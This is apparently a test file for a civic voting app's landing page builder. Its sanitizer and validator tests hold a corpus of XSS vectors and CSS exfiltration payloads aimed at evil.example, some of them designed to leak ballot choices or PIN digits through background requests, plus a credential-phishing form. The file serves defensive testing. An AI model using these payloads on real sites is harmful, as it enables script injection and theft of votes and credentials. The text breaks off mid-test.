// NOT FOR PROFIT — civic public good, not a commercial product.
// Landing page builder: schema, draft / preview / publish / history, the API
// (session + CSRF and personal API keys), revision conflicts, audit, custom
// CSS / HTML safety, safe mode, fork-file defaults and theme import / export.

import assert from 'node:assert/strict';
import { mkdtemp, rm, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { after, before, describe, test } from 'node:test';

import { SUPPORTED_LOCALES } from '../public/i18n.js';
import { safeUrl } from '../public/theme-policy.js';
import { themeCss } from '../src/layout.mjs';
import { createApp, withCustomCss, withThemeColors } from '../src/server.mjs';
import {
  LANDING_LANGS,
  SECTION_TYPES,
  defaultSections,
  exportTheme,
  loadForkDefaults,
  repairTheme,
  themeFromFile,
  themeWarnings,
  validateLanding,
  validateSection,
  validateTheme,
} from '../src/landing.mjs';
import { sanitizeCustomHtml, validateCustomCss } from '../src/themeSanitize.mjs';
import { renderMarkdown } from '../public/markdown-lite.js';

/** Minimal element factory so the Markdown renderer can run without a DOM. */
function fakeH(tag, attrs = {}, ...children) {
  const node = {
    tag,
    attrs: { ...attrs },
    children: [],
    append(...kids) {
      this.children.push(...kids.flat());
    },
    get lastChild() {
      return this.children[this.children.length - 1];
    },
  };
  if (attrs.text != null) node.children.push(String(attrs.text));
  node.append(...children);
  return node;
}
const toHtml = (n) =>
  typeof n === 'string'
    ? n.replace(/&/g, '&amp;').replace(/</g, '&lt;')
    : `<${n.tag}${Object.entries(n.attrs).filter(([k]) => k !== 'text').map(([k, v]) => ` ${k}="${v}"`).join('')}>${n.children.map(toHtml).join('')}</${n.tag}>`;
const md = (src) => renderMarkdown(fakeH, src).map(toHtml).join('');

function applyCookies(res, jar) {
  const list = typeof res.headers.getSetCookie === 'function' ? res.headers.getSetCookie() : [];
  for (const c of list) {
    const pair = c.split(';')[0];
    const i = pair.indexOf('=');
    if (i !== -1) jar.cookies[pair.slice(0, i).trim()] = pair.slice(i + 1).trim();
  }
}

function harness() {
  const ctx = { base: '', server: null, store: null, tmp: '' };
  ctx.api = async (method, url, { body, jar, headers = {}, csrf = true } = {}) => {
    const h = { ...headers };
    if (jar) h.cookie = Object.entries(jar.cookies).map(([k, v]) => `${k}=${v}`).join('; ');
    if (jar?.csrf && csrf && method !== 'GET') h['x-csrf-token'] = jar.csrf;
    let payload;
    if (body !== undefined) {
      payload = JSON.stringify(body);
      h['content-type'] = 'application/json';
    }
    const res = await fetch(ctx.base + url, { method, headers: h, body: payload, redirect: 'manual' });
    if (jar) applyCookies(res, jar);
    const text = await res.text();
    let json = null;
    try {
      json = JSON.parse(text);
    } catch {
      json = null;
    }
    return { res, json, text, status: res.status };
  };
  ctx.login = async (handle, role) => {
    const jar = { cookies: {}, csrf: null };
    const r = await ctx.api('POST', '/api/auth/dev-login', { body: role ? { handle, role } : { handle }, jar });
    assert.equal(r.status, 200, r.json?.error);
    const me = await ctx.api('GET', '/api/site-admin/me', { jar });
    jar.csrf = me.json.csrfToken;
    return jar;
  };
  ctx.start = async (overrides = {}) => {
    ctx.tmp = await mkdtemp(path.join(os.tmpdir(), 'zkv-landing-'));
    const created = await createApp({
      dataDir: ctx.tmp,
      allowDevLogin: true,
      adminHandle: 'admin',
      quiet: true,
      port: 0,
      layoutFile: path.join(ctx.tmp, 'no-layout.json'),
      layoutOverrideModule: path.join(ctx.tmp, 'no-override.mjs'),
      landingFile: path.join(ctx.tmp, 'landing.json'),
      customCssFile: path.join(ctx.tmp, 'custom.css'),
      customHeaderFile: path.join(ctx.tmp, 'header.html'),
      customFooterFile: path.join(ctx.tmp, 'footer.html'),
      ...(typeof overrides === 'function' ? await overrides(ctx.tmp) : overrides),
    });
    ctx.store = created.store;
    ctx.server = await new Promise((resolve, reject) => {
      const s = created.app.listen(0, '127.0.0.1', () => resolve(s));
      s.on('error', reject);
    });
    ctx.base = `http://127.0.0.1:${ctx.server.address().port}`;
  };
  ctx.stop = async () => {
    await new Promise((resolve) => ctx.server.close(resolve));
    await rm(ctx.tmp, { recursive: true, force: true });
  };
  return ctx;
}

describe('landing schema', () => {
  test('the language list matches the UI locales', () => {
    assert.deepEqual([...LANDING_LANGS], [...SUPPORTED_LOCALES]);
  });

  test('the default sections reproduce the built-in home, in order', () => {
    const v = validateLanding({ sections: defaultSections() });
    assert.deepEqual(
      v.sections.map((s) => s.type),
      ['intro', 'cta_row', 'demo_note', 'open_count', 'cms_home', 'how_it_works', 'calendar', 'footer_hint'],
    );
  });

  test('every section type validates with minimal props', () => {
    const minimal = {
      hero: { heading: 'Hi' },
      rich_text: { markdown: 'Hello **world**' },
      image: { url: '/brand-mark.svg', alt: 'Logo' },
      features: { items: [{ title: 'A' }, { title: 'B' }] },
      cta: { label: 'Go', href: '/register' },
      faq: { items: [{ q: 'Why?', a: 'Because.' }] },
      elections: { filter: 'all', limit: 3 },
      stats: { items: ['open_elections'] },
      html: { html: '<p>Hi</p>' },
      spacer: { size: 'large' },
      plugin: { plugin: 'announcement-banner', slot: 'landing' },
    };
    for (const type of SECTION_TYPES) {
      const s = validateSection({ id: `s-${type.replace(/_/g, '-')}`, type, props: minimal[type] || {} });
      assert.equal(s.type, type);
    }
  });

  test('invalid props are refused with a field and a plain message', () => {
    const cases = [
      [{ id: 'x', type: 'nope' }, /unknown type/],
      [{ id: 'X Y', type: 'divider' }, /id must be/],
      [{ id: 'x', type: 'hero', props: {} }, /hero heading is required/],
      [{ id: 'x', type: 'hero', props: { heading: 'h', buttons: [{ label: 'a', href: 'javascript:alert(1)' }] } }, /link/],
      [{ id: 'x', type: 'hero', props: { heading: 'h', buttons: [1, 2, 3, 4] } }, /more than 3/],
      [{ id: 'x', type: 'hero', props: { heading: 'h', background: 'red; x:y' } }, /hex color/],
      [{ id: 'x', type: 'image', props: { url: '/a.png' } }, /alt text/],
      [{ id: 'x', type: 'image', props: { url: 'http://insecure.example/a.png', alt: 'a' } }, /https URL/],
      [{ id: 'x', type: 'features', props: { items: [{ title: 'only one' }] } }, /at least 2/],
      [{ id: 'x', type: 'features', props: { columns: 5, items: [{ title: 'a' }, { title: 'b' }] } }, /columns/],
      [{ id: 'x', type: 'elections', props: { filter: 'secret' } }, /filter/],
      [{ id: 'x', type: 'stats', props: { items: ['voter_emails'] } }, /stats/],
      [{ id: 'x', type: 'divider', audience: 'everyone' }, /audience/],
      [{ id: 'x', type: 'divider', langs: ['xx'] }, /language/],
      [{ id: 'x', type: 'divider', anchor: 'main' }, /anchor/],
      [{ id: 'x', type: 'divider', cssClass: 'a"b' }, /CSS class/],
      [{ id: 'x', type: 'plugin', props: { plugin: '../evil', slot: 'landing' } }, /plugin/],
    ];
    for (const [input, re] of cases) {
      assert.throws(() => validateSection(input), (err) => err.status === 400 && err.extra?.code === 'LANDING_INVALID' && re.test(err.message), JSON.stringify(input));
    }
    assert.throws(() => validateLanding({ sections: [{ id: 'a', type: 'divider' }, { id: 'a', type: 'spacer' }] }), /share the id/);
  });

  test('a decorative image may skip alt text', () => {
    const s = validateSection({ id: 'x', type: 'image', props: { url: '/a.png', decorative: true } });
    assert.equal(s.props.alt, '');
    assert.equal(s.props.decorative, true);
  });

  test('warnings: low hero contrast, no main heading, CSS that hides', () => {
    const t = validateTheme({
      landing: { sections: [{ id: 'h', type: 'hero', props: { heading: 'x', background: '#ffffff', textColor: '#eeeeee' } }] },
      css: '.x { display: none }',
    });
    const codes = themeWarnings(t).map((w) => w.code);
    assert.ok(codes.includes('LOW_CONTRAST'));
    assert.ok(codes.includes('CSS_HIDES'));
    const none = validateTheme({ landing: { sections: [{ id: 'd', type: 'divider' }] } });
    assert.ok(themeWarnings(none).some((w) => w.code === 'NO_MAIN_HEADING'));
  });
});

describe('rich text (Markdown subset)', () => {
  test('headings start at h2, inline formatting and lists', () => {
    assert.equal(md('# Title'), '<h2>Title</h2>');
    assert.equal(md('### Small'), '<h4>Small</h4>');
    assert.equal(md('Hello **bold** and *it* and `x<y`'), '<p>Hello <strong>bold</strong> and <em>it</em> and <code>x&lt;y</code></p>');
    assert.equal(md('- a\n- b\n\n1. one\n2. two'), '<ul><li>a</li><li>b</li></ul><ol><li>one</li><li>two</li></ol>');
    assert.equal(md('> quoted **text**'), '<blockquote><p>quoted <strong>text</strong></p></blockquote>');
    assert.equal(md('a\n\n---\n\nb'), '<p>a</p><hr class="hr"></hr><p>b</p>');
  });
  test('links follow the safe URL rules; markup in text stays text', () => {
    assert.equal(md('[FAQ](/faq)'), '<p><a href="/faq" data-nav="">FAQ</a></p>');
    assert.equal(md('[City](https://city.example)'), '<p><a href="https://city.example" rel="noopener noreferrer">City</a></p>');
    assert.equal(md('[x](javascript:alert(1))'), '<p>x)</p>');
    assert.equal(md('[x](data:text/html,hi)'), '<p>x</p>');
    assert.equal(md('<script>alert(1)</script>'), '<p>&lt;script>alert(1)&lt;/script></p>');
  });
});

describe('custom CSS validator', () => {
  test('accepts ordinary CSS and embedded images and fonts', () => {
    for (const css of [
      'body { color: #111; scroll-behavior: smooth; overscroll-behavior: contain }',
      '.hero { background: url("data:image/png;base64,iVBORw0KGgo=") }',
      ".hero { background: url( 'data:image/svg+xml,%3Csvg xmlns=%22http://www.w3.org/2000/svg%22/%3E' ) no-repeat }",
      '@media (max-width: 40rem) { .x { display: block } }',
      '@font-face { font-family: X; src: url(data:font/woff2;base64,d09GMgAB) format("woff2") }',
      '.mask { mask: url(#cut); content: "see https://example.org/ and /* this */" }',
    ]) {
      assert.equal(validateCustomCss(css), css.trim());
    }
  });

  test('refuses every address: on a ballot page the request itself would tell a choice or a PIN', () => {
    const leaks = [
      '.choice:has(input[value="yes"]:checked) { background: url(https://evil.example/?yes) }',
      '.pin-key[data-digit="7"]:active { background: url(/x?7) }',
      '@font-face { font-family: x; src: url(https://evil.example/7.woff2); unicode-range: U+37 }',
      ':root { --x: url(//evil.example/a) }',
      // Read as a browser reads it: none of these hides the address.
      'a { content: "/*" } b { background: url(https://evil.example/) } c { content: "*/" }',
      'a { content: "\r; } b { background: url(https://evil.example/) } c { content: " }',
      'a { background: \\75 rl(https://evil.example/) }',
      'a { background: u\\72\nl("https://evil.example/") }',
      'a { background: URL(\t"https://evil.example/" ) }',
      'a { background: url(https://evil.example/',
      'a { background: image-set("https://evil.example/" 1x) }',
      'a { background: -webkit-image-set(url(https://evil.example/) 1x) }',
      'a { background: cross-fade(url(data:image/png,), "https://evil.example/", 50%) }',
      '@font-face { font-family: x; src: src("https://evil.example/") }',
      'a { mask: url("data:image/svg+xml,<svg><image href=\'https://evil.example/\'/></svg>#m") }',
      'a { mask: url("data:image/svg+xml;base64,PHN2Zz48aW1hZ2UgaHJlZj0iaHR0cHM6Ly9ldmlsLmV4YW1wbGUvIi8+PC9zdmc+#m") }',
      '@im\\70ort "data:text/css,a{}";',
      '/* a */@import/**/"https://evil.example/x.css";',
    ];
    for (const css of leaks) assert.throws(() => validateCustomCss(css), (err) => err.status === 400 && err.extra.field === 'css', css);
  });

  test('a lazy image in custom HTML would load when CSS shows it, so images always load with the page', () => {
    assert.equal(
      sanitizeCustomHtml('<img id="custom-yes" loading="lazy" src="https://cdn.example.org/a.png" alt="">'),
      '<img id="custom-yes" src="https://cdn.example.org/a.png" alt="" />',
    );
  });

  test('a stored theme keeps every part this version can use', () => {
    const { theme, problems } = repairTheme({
      landing: { sections: [{ id: 'a', type: 'hero', props: { heading: 'Kept' } }, { id: 'b', type: 'from_a_newer_version' }, { id: 'a', type: 'divider' }] },
      css: 'body { color: red } .hero { background: center / cover url(https://cdn.example.org/a.png) } a { color: blue }',
      headerHtml: '<p>Kept</p>',
    });
    assert.deepEqual(theme.landing.sections.map((s) => s.props.heading), ['Kept']);
    assert.equal(theme.css, 'body { color: red } .hero { background: center / cover url(data:,) } a { color: blue }');
    assert.equal(theme.headerHtml, '<p>Kept</p>');
    assert.equal(problems.length, 3);
    assert.match(problems.join('\n'), /unknown type from_a_newer_version[\s\S]*share the id a[\s\S]*cdn\.example\.org/);
    assert.deepEqual(validateTheme(theme), theme, 'what is left is valid');
    assert.deepEqual(repairTheme('garbage').theme, validateTheme({}));
  });

  test('refuses script vectors, imports and foreign url()', () => {
    for (const css of [
      '</style><script>alert(1)</script>',
      'a { width: expression(alert(1)) }',
      'a { background: url(javascript:alert(1)) }',
      'a { -moz-binding: url(/x.xml#x) }',
      'a { behavior: url(/x.htc) }',
      '@import url(/other.css);',
      '@import "https://evil.example/x.css";',
      'a { background: url(http://insecure.example/a.png) }',
      'a { background: url(//evil.example/a.png) }',
      'a { background: url(data:image/svg+xml,<svg onload=alert(1)>) }',
      'a { width: \\65 xpression(alert(1)) }',
      'a { background: url(\\6a avascript:alert(1)) }',
      'a { background: url(java/**/script:alert(1)) }',
      'a { b: image-set("http://x.example/a.png" 1x) }',
      `a { b: c }${'x'.repeat(512 * 1024)}`,
    ]) {
      assert.throws(() => validateCustomCss(css), (err) => err.status === 400 && err.extra.field === 'css', css.slice(0, 60));
    }
  });
});

describe('custom HTML sanitizer (XSS corpus)', () => {
  const vectors = [
    '<script>alert(1)</script>',
    '<SCRIPT SRC=https://evil.example/x.js></SCRIPT>',
    '<img src=x onerror=alert(1)>',
    '<IMG SRC="javascript:alert(1)">',
    '<img src="https://e.example/a.png" onerror="alert(1)">',
    '<svg onload=alert(1)><circle r=1 /></svg>',
    '<svg><script>alert(1)</script></svg>',
    '<a href="javascript:alert(1)">x</a>',
    '<a href="JaVaScRiPt:alert(1)">x</a>',
    '<a href="jav&#x09;ascript:alert(1)">x</a>',
    '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">x</a>',
    '<a href="&#x6A;avascript:alert(1)">x</a>',
    '<a href=" javascript:alert(1)">x</a>',
    '<a href="java\nscript:alert(1)">x</a>',
    '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>',
    '<a href="vbscript:msgbox(1)">x</a>',
    '<a href="//evil.example">x</a>',
    '<iframe src="https://evil.example"></iframe>',
    '<object data="x"></object><embed src="x">',
    '<form action="https://evil.example"><input name="pw"><button>go</button></form>',
    '<meta http-equiv="refresh" content="0;url=https://evil.example">',
    '<link rel="stylesheet" href="https://evil.example/x.css">',
    '<base href="https://evil.example/">',
    '<style>body{display:none}</style>',
    '<div style="background:url(javascript:alert(1))">x</div>',
    '<p onclick="alert(1)" onmouseover=alert(1)>x</p>',
    '<<script>script>alert(1)<</script>/script>',
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
    '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
    '<details open ontoggle=alert(1)>x</details>',
    '<a href="https://ok.example" target="_blank">x</a>',
    '<p id="main">clobber</p>',
    '<img src="https://a.example/x.png" srcset="javascript:alert(1) 1x">',
    '<table><tr><td background="javascript:alert(1)">x</td></tr></table>',
    '<div><p>unclosed <b>bold',
    '<a href="https://ok.example"><<img src=x onerror=alert(1)>>',
    '<!--<img src=x onerror=alert(1)>-->',
    '<![CDATA[<img src=x onerror=alert(1)>]]>',
    '<x onclick=alert(1)>custom</x>',
  ];

  test('no vector survives as script, handler, style or unsafe URL', () => {
    for (const v of vectors) {
      const out = sanitizeCustomHtml(v);
      assert.doesNotMatch(out, /<script|<svg|<iframe|<object|<embed|<form|<input|<meta|<link|<base|<style|<math/i, v);
      assert.doesNotMatch(out, /\son[a-z]+\s*=/i, v);
      assert.doesNotMatch(out, /style\s*=/i, v);
      assert.doesNotMatch(out, /javascript:|vbscript:|data:/i, v);
      assert.doesNotMatch(out, /href="\/\//i, v);
      assert.doesNotMatch(out, /id="main"/, v);
      assert.equal(sanitizeCustomHtml(out), out, `idempotent: ${v}`);
    }
  });

  test('keeps the structure an operator needs', () => {
    const html =
      '<nav aria-label="Partners"><ul><li><a href="/faq">FAQ</a></li><li><a href="https://city.example">City</a></li><li><a href="mailto:clerk@city.example">Mail</a></li></ul></nav>' +
      '<figure><picture><source srcset="/a.webp 1x, /a@2x.webp 2x" type="image/webp"><img src="/a.png" alt="Seal" width="80" height="80" loading="lazy"></picture><figcaption>City seal</figcaption></figure>' +
      '<p id="custom-hours" class="hours note"><strong>Open</strong> 7–8</p><table><thead><tr><th scope="col">Day</th></tr></thead><tbody><tr><td>Mon</td></tr></tbody></table>';
    const out = sanitizeCustomHtml(html);
    for (const keep of ['<nav aria-label="Partners">', 'href="/faq"', 'href="mailto:clerk@city.example"', 'rel="noopener noreferrer"', '<picture>', 'srcset="/a.webp 1x, /a@2x.webp 2x"', 'alt="Seal"', 'id="custom-hours"', 'class="hours note"', '<th scope="col">']) {
      assert.ok(out.includes(keep), `${keep} in ${out}`);
    }
  });

  test('safeUrl allows only site paths, https, anchors and mailto', () => {
    assert.equal(safeUrl('/vote'), '/vote');
    assert.equal(safeUrl('https://a.example/x'), 'https://a.example/x');
    assert.equal(safeUrl('#top', { link: true }), '#top');
    assert.equal(safeUrl('#top'), '');
    for (const bad of ['//a.example', 'http://a.example', 'javascript:alert(1)', 'data:,x', '/\\evil', '/x y', 'https://user:pw@a.example/', 'mailto:x@y.zz']) {
      assert.equal(safeUrl(bad), '', bad);
    }
  });
});

describe('fork-level files', () => {
  test('valid files become the fork default; an invalid part logs and is left out', async () => {
    const dir = await mkdtemp(path.join(os.tmpdir(), 'zkv-fork-'));
    try {
      await writeFile(path.join(dir, 'landing.json'), JSON.stringify({ sections: [{ id: 'hello', type: 'hero', props: { heading: 'Fork hello' } }] }));
      await writeFile(path.join(dir, 'custom.css'), '@import url(/x.css); a { color: red }');
      await writeFile(path.join(dir, 'header.html'), '<p>Hi<script>alert(1)</script></p>');
      const logs = [];
      const fork = loadForkDefaults(
        {
          landingFile: path.join(dir, 'landing.json'),
          customCssFile: path.join(dir, 'custom.css'),
          customHeaderFile: path.join(dir, 'header.html'),
          customFooterFile: path.join(dir, 'missing.html'),
        },
        (m) => logs.push(m),
      );
      assert.equal(fork.sources.landing, 'file');
      assert.equal(fork.theme.landing.sections[0].props.heading, 'Fork hello');
      assert.equal(fork.sources.css, 'file');
      assert.equal(fork.theme.css, '@removed url(data:,); a { color: red }');
      assert.equal(fork.sources.headerHtml, 'file');
      assert.equal(fork.theme.headerHtml, '<p>Hi</p>');
      assert.equal(fork.sources.footerHtml, 'builtin');
      assert.ok(logs.some((m) => /custom\.css/.test(m) && /@import/.test(m)), logs.join('\n'));
      await writeFile(path.join(dir, 'landing.json'), '{ not json');
      const broken = loadForkDefaults({ landingFile: path.join(dir, 'landing.json') }, () => {});
      assert.equal(broken.sources.landing, 'builtin');
      assert.deepEqual(broken.theme.landing.sections.map((s) => s.id), defaultSections().map((s) => s.id));
      assert.equal(broken.errors.length, 1);
    } finally {
      await rm(dir, { recursive: true, force: true });
    }
  });

  test('the shipped example files validate', async () => {
    const root = path.resolve(import.meta.dirname, '../site');
    const fork = loadForkDefaults(
      {
        landingFile: path.join(root, 'landing.example.json'),
        customCssFile: path.join(root, 'custom.example.css'),
        customHeaderFile: path.join(root, 'header.example.html'),
        customFooterFile: path.join(root, 'footer.example.html'),
      },
      (m) => assert.fail(m),
    );
    assert.deepEqual(Object.values(fork.sources), ['file', 'file', 'file', 'file']);
    const types = new Set(fork.theme.landing.sections.map((s) => s.type));
    for (const t of SECTION_TYPES) assert.ok(types.has(t), `landing.example.json shows ${t}`);
  });

  test('export / import roundtrip uses the same validation', () => {
    const theme = validateTheme({ landing: { sections: [{ id: 'a', type: 'rich_text', props: { markdown: '# Hi' } }] }, css: 'a{color:red}', footerHtml: '<p>f</p>' });
    const file = JSON.parse(JSON.stringify(exportTheme(theme, { name: 'Civic blue' })));
    assert.equal(file.format, 'zk-voting-theme');
    assert.deepEqual(themeFromFile(file), theme);
    assert.throws(() => themeFromFile({ ...file, theme: { ...file.theme, css: '@import "x";' } }), /@import/);
    assert.throws(() => themeFromFile({ format: 'something-else' }), /format/);
  });
});

describe('custom CSS link placement', () => {
  const html = '<html><head><link rel="stylesheet" href="/styles.css" /><link rel="stylesheet" href="/voter-theme.css" /></head><body></body></html>';
  const svc = { published: () => ({ css: 'a{color:red}' }), cssVersion: () => '0123456789abcdef' };
  test('linked after the last stylesheet on public pages', () => {
    const out = withCustomCss(html, { pathname: '/', file: 'index.html', safeMode: false, landingService: svc });
    assert.match(out, /voter-theme\.css" \/>\n\s+<link rel="stylesheet" href="\/site\/custom-0123456789abcdef\.css" data-custom-css \/>/);
  });
  test('Appearance colours come before it, so the custom CSS has the last word; neither in safe mode', () => {
    const layout = { theme: { light: { card: '#ffffff' }, dark: {} } };
    const page = (safeMode) => withCustomCss(withThemeColors(html, { css: safeMode ? '' : themeCss(layout), layout }), { pathname: '/', file: 'index.html', safeMode, landingService: svc });
    assert.match(page(false), /voter-theme\.css"[\s\S]*\/api\/layout\/theme-[0-9a-f]{16}\.css" data-layout-theme \/>\s+<link [^>]*data-custom-css/);
    assert.equal(page(true), html);
    assert.equal(withThemeColors(html, { css: '' }), html);
  });
  test('never on admin pages, setup, or in safe mode', () => {
    for (const [pathname, file] of [['/site-admin', 'site-admin.html'], ['/admin', 'admin.html'], ['/back-office', 'back-office.html'], ['/office', 'index.html'], ['/office/pages', 'index.html'], ['/setup', 'index.html'], ['/explorer', 'admin.html']]) {
      assert.equal(withCustomCss(html, { pathname, file, safeMode: false, landingService: svc }), html, pathname);
    }
    assert.equal(withCustomCss(html, { pathname: '/', file: 'index.html', safeMode: true, landingService: svc }), html);
  });
});

describe('landing API', () => {
  const h = harness();
  let admin;
  let designer;
  let voter;
  let officerKey;
  let readKey;
  let voterOfficerKey;

  before(async () => {
    await h.start();
    admin = await h.login('admin');
    designer = await h.login('dana', 'designer');
    voter = await h.login('vic', 'voter');
    const mk = async (jar, level) => {
      const r = await h.api('POST', '/api/me/api-keys', { jar, body: { name: `k-${level}`, level, expiresIn: '7d' } });
      assert.equal(r.status, 201, r.json?.error);
      return { secret: r.json.secret, id: r.json.apiKey.id };
    };
    officerKey = await mk(designer, 'officer');
    readKey = await mk(designer, 'read');
    voterOfficerKey = await mk(voter, 'officer');
  });
  after(() => h.stop());

  const bearer = (k) => ({ authorization: `Bearer ${k.secret}` });

  test('the public page starts as the built-in sections', async () => {
    const r = await h.api('GET', '/api/landing');
    assert.equal(r.status, 200);
    assert.deepEqual(r.json.landing.sections.map((s) => s.id), defaultSections().map((s) => s.id));
    assert.equal(r.json.preview, false);
    assert.equal(r.json.cssUrl, null);
  });

  test('editor routes need edit_layout; voters and anonymous are refused', async () => {
    assert.equal((await h.api('GET', '/api/landing/draft')).status, 401);
    const v = await h.api('GET', '/api/landing/draft', { jar: voter });
    assert.equal(v.status, 403);
    assert.equal(v.json.code, 'CAPABILITY');
    const vk = await h.api('PUT', '/api/landing/draft', { headers: bearer(voterOfficerKey), body: { css: 'a{}' } });
    assert.equal(vk.status, 403);
    assert.equal(vk.json.code, 'CAPABILITY');
    const d = await h.api('GET', '/api/landing/draft', { jar: designer });
    assert.equal(d.status, 200);
    assert.equal(d.res.headers.get('etag'), `"${d.json.revision}"`);
    assert.ok(d.json.schema.contentTypes.includes('hero'));
  });

  test('session writes need the CSRF token', async () => {
    const r = await h.api('PUT', '/api/landing/draft', { jar: designer, csrf: false, body: { css: 'a{}' } });
    assert.equal(r.status, 403);
    assert.equal(r.json.code, 'CSRF');
  });

  test('draft, preview isolation, publish, and the live page', async () => {
    const start = await h.api('GET', '/api/landing/draft', { jar: designer });
    const put = await h.api('PUT', '/api/landing/draft', {
      jar: designer,
      headers: { 'if-match': `"${start.json.revision}"` },
      body: {
        landing: { sections: [{ id: 'welcome', type: 'hero', props: { heading: 'Draft hello' } }, ...defaultSections()] },
        css: '.landing-hero { outline: 1px solid red }',
        headerHtml: '<p class="banner">Header <script>alert(1)</script></p>',
      },
    });
    assert.equal(put.status, 200, put.json?.error);
    assert.equal(put.json.draft.headerHtml, '<p class="banner">Header </p>');
    // Not live yet; preview only for an editor.
    const live = await h.api('GET', '/api/landing');
    assert.equal(live.json.landing.sections[0].id, 'intro');
    const sneaky = await h.api('GET', '/api/landing?preview=1', { jar: voter });
    assert.equal(sneaky.json.preview, false);
    assert.equal(sneaky.json.landing.sections[0].id, 'intro');
    const anonCss = await h.api('GET', '/site/custom.css?preview=1');
    assert.equal(anonCss.text, '');
    const preview = await h.api('GET', '/api/landing?preview=1', { jar: designer });
    assert.equal(preview.json.preview, true);
    assert.equal(preview.json.landing.sections[0].props.heading, 'Draft hello');
    const previewCss = await h.api('GET', '/site/custom.css?preview=1', { jar: designer });
    assert.match(previewCss.text, /outline/);
    // The HTML has no custom stylesheet until publish.
    assert.doesNotMatch((await h.api('GET', '/')).text, /data-custom-css/);

    const pub = await h.api('POST', '/api/landing/publish', { jar: designer, body: { baseRevision: put.json.revision } });
    assert.equal(pub.status, 200, pub.json?.error);
    assert.equal(pub.json.version, 1);
    assert.equal(pub.json.meta.hasDraft, false);
    const after = await h.api('GET', '/api/landing');
    assert.equal(after.json.landing.sections[0].props.heading, 'Draft hello');
    assert.equal(after.json.headerHtml, '<p class="banner">Header </p>');
    assert.match(after.json.cssUrl, /^\/site\/custom-[0-9a-f]{16}\.css$/);
    const home = await h.api('GET', '/');
    assert.match(home.text, /href="\/site\/custom-[0-9a-f]{16}\.css(\?v=[^"]*)?" data-custom-css/);
    assert.doesNotMatch((await h.api('GET', '/?safe_mode=1')).text, /data-custom-css/);
    const sa = await h.api('GET', '/site-admin', { jar: admin });
    assert.doesNotMatch(sa.text, /data-custom-css/);
    const css = await h.api('GET', after.json.cssUrl);
    assert.match(css.res.headers.get('cache-control'), /immutable/);
    assert.match(css.text, /outline/);
    const etag = css.res.headers.get('etag');
    const again = await h.api('GET', '/site/custom.css', { headers: { 'if-none-match': etag } });
    assert.equal(again.status, 304, `${etag} ${again.res.headers.get('etag')} ${again.text.slice(0, 80)}`);
  });

  test('stale revisions get 409 so a bot and a person never overwrite each other', async () => {
    const cur = await h.api('GET', '/api/landing/draft', { headers: bearer(officerKey) });
    const a = await h.api('PUT', '/api/landing/draft', { headers: { ...bearer(officerKey), 'if-match': `"${cur.json.revision}"` }, body: { css: 'a{color:blue}' } });
    assert.equal(a.status, 200);
    const b = await h.api('PUT', '/api/landing/draft', { jar: designer, body: { css: 'a{color:green}', baseRevision: cur.json.revision } });
    assert.equal(b.status, 409);
    assert.equal(b.json.code, 'REVISION_CONFLICT');
    assert.equal(b.json.revision, a.json.revision);
    const pub = await h.api('POST', '/api/landing/publish', { jar: designer, headers: { 'if-match': `"${cur.json.revision}"` } });
    assert.equal(pub.status, 409);
  });

  test('section operations: add, update, move, duplicate, delete', async () => {
    let rev = (await h.api('GET', '/api/landing/draft', { headers: bearer(officerKey) })).json.revision;
    const add = await h.api('POST', '/api/landing/draft/sections', {
      headers: bearer(officerKey),
      body: { baseRevision: rev, position: 0, section: { type: 'rich_text', props: { markdown: '## Hours\n\nOpen **daily**.' } } },
    });
    assert.equal(add.status, 201, add.json?.error);
    const id = add.json.sectionId;
    assert.equal(add.json.draft.landing.sections[0].id, id);
    rev = add.json.revision;
    const bad = await h.api('POST', '/api/landing/draft/sections', { headers: bearer(officerKey), body: { section: { type: 'image', props: { url: '/a.png' } } } });
    assert.equal(bad.status, 400);
    assert.match(bad.json.error, /alt text/);
    const upd = await h.api('PATCH', `/api/landing/draft/sections/${id}`, { headers: { ...bearer(officerKey), 'if-match': `"${rev}"` }, body: { langs: ['es'], props: { markdown: '## Horario' } } });
    assert.equal(upd.status, 200, upd.json?.error);
    assert.deepEqual(upd.json.draft.landing.sections[0].langs, ['es']);
    const typeChange = await h.api('PATCH', `/api/landing/draft/sections/${id}`, { headers: bearer(officerKey), body: { type: 'hero' } });
    assert.equal(typeChange.status, 400);
    const down = await h.api('POST', `/api/landing/draft/sections/${id}/move`, { headers: bearer(officerKey), body: { direction: 'down' } });
    assert.equal(down.json.position, 1);
    assert.equal(down.json.draft.landing.sections[1].id, id);
    const top = await h.api('POST', `/api/landing/draft/sections/${id}/move`, { headers: bearer(officerKey), body: { to: 0 } });
    assert.equal(top.json.draft.landing.sections[0].id, id);
    const dup = await h.api('POST', `/api/landing/draft/sections/${id}/duplicate`, { headers: bearer(officerKey), body: {} });
    assert.equal(dup.status, 201);
    assert.notEqual(dup.json.sectionId, id);
    assert.equal(dup.json.draft.landing.sections[1].id, dup.json.sectionId);
    const del = await h.api('DELETE', `/api/landing/draft/sections/${dup.json.sectionId}`, { headers: bearer(officerKey) });
    assert.equal(del.status, 200);
    assert.ok(!del.json.draft.landing.sections.some((s) => s.id === dup.json.sectionId));
    const missing = await h.api('DELETE', '/api/landing/draft/sections/nope', { headers: bearer(officerKey) });
    assert.equal(missing.status, 404);
  });

  test('a read-only key may read but not write; keys need no CSRF', async () => {
    assert.equal((await h.api('GET', '/api/landing/draft', { headers: bearer(readKey) })).status, 200);
    assert.equal((await h.api('GET', '/api/landing/history', { headers: bearer(readKey) })).status, 200);
    for (const [method, url] of [['PUT', '/api/landing/draft'], ['POST', '/api/landing/publish'], ['POST', '/api/landing/draft/sections'], ['POST', '/api/landing/import']]) {
      const r = await h.api(method, url, { headers: bearer(readKey), body: {} });
      assert.equal(r.status, 403, `${method} ${url}`);
      assert.equal(r.json.code, 'API_KEY_SCOPE');
    }
  });

  test('publish via API is live on "/" and audited with the key id', async () => {
    const pub = await h.api('POST', '/api/landing/publish', { headers: bearer(officerKey), body: {} });
    assert.equal(pub.status, 200, pub.json?.error);
    const live = await h.api('GET', '/api/landing');
    assert.equal(live.json.landing.sections[0].props.markdown, '## Horario');
    const audit = await h.api('GET', '/api/site-admin/audit?area=landing&action=landing.publish', { jar: admin });
    assert.equal(audit.status, 200);
    const entry = audit.json.entries.find((e) => e.keyId === officerKey.id);
